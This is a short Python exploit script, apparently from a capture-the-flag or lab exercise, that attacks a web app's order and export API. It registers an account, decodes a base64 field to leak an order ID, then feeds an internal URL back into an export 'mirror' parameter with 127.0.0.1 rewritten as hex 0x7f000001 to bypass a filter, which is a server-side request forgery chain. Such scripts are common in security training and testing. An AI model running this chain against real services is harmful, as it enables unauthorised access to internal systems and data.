import base64, json, re
from race import raw_post, raw_get, txt

def sess(u,p):
    st,hd,bd=raw_post("/login",{"username":u,"password":p})
    return hd.get("Set-Cookie","").split(";")[0]

u="fresh_%d"%__import__("random").randint(1000,9999)
st,_,_=raw_post("/register",{"username":u,"password":"Passw0rd!"})
ck=sess(u,"Passw0rd!")
print("[reg]", u, "status", st)

st,_,bd=raw_post("/api/export","{}",cookie=ck)
j=json.loads(txt(bd)); print("[export]", j["context"])
oid=base64.b64decode(j["context"]).decode().split(":",1)[1]

st,_,bd=raw_get("/api/order/"+oid, cookie=ck)
d=json.loads(txt(bd)); print("[order]", d["receipt_ref"])

body=json.dumps({"mirror": d["receipt_ref"].replace("127.0.0.1","0x7f000001")})
st,hd,bd=raw_post("/api/export", body, cookie=ck)
r=json.loads(txt(bd))
print("[ssrf]", r.get("mirror_result",{}).get("body","")[:160])
